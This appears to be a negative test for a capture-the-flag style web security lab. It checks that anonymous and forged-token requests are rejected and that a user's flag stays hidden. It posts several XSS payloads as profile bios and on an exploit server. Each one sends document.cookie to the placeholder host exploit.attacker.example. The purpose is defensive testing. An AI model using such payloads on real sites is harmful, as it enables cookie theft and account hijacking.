import { assert, type Ctx } from '../../cli/harness.ts';

export default async function negative(ctx: Ctx) {
  const anon = ctx.anon();
  assert((await anon.get('/workbench')).status === 401, 'anonymous request must be rejected');
  assert((await anon.get('/enter')).status === 401, '/enter without token');
  assert(
    (await anon.get('/enter?token=' + ctx.forgeToken('wrong-secret', 'u_x'))).status === 401,
    'forged token',
  );

  const c = await ctx.enter('u_normal');
  const clean = (r: { text: string }, what: string) =>
    assert(
      !r.text.includes(ctx.flag('u_normal')),
      what + ' must not reveal the flag: ' + r.text.slice(0, 600),
    );
  clean(await c.get('/workbench'), 'workbench');
  await c.post('/exploit-server', {
    html: "location.href='https://exploit.attacker.example/c?'+document.cookie",
  });
  for (const bio of [
    '<img src=x onerror="fetch(`https://exploit.attacker.example/c?`+document.cookie)">',
    '<script>fetch(`https://exploit.attacker.example/c?`+document.cookie)</script>',
    '<script src="https://exploit.attacker.example/x.js"></script>',
    '<meta http-equiv="refresh" content="0;url=https://exploit.attacker.example/c?x">',
    '<iframe srcdoc="<script>fetch(`https://exploit.attacker.example/c?`+document.cookie)</script>"></iframe>',
  ]) {
    await c.post('/site/profile', { bio });
    clean(await c.post('/exploit-server/deliver', {}), 'bio ' + bio);
  }
  assert(ctx.flag('u_normal') !== ctx.flag('u_other'), 'flags differ per tenant');
}
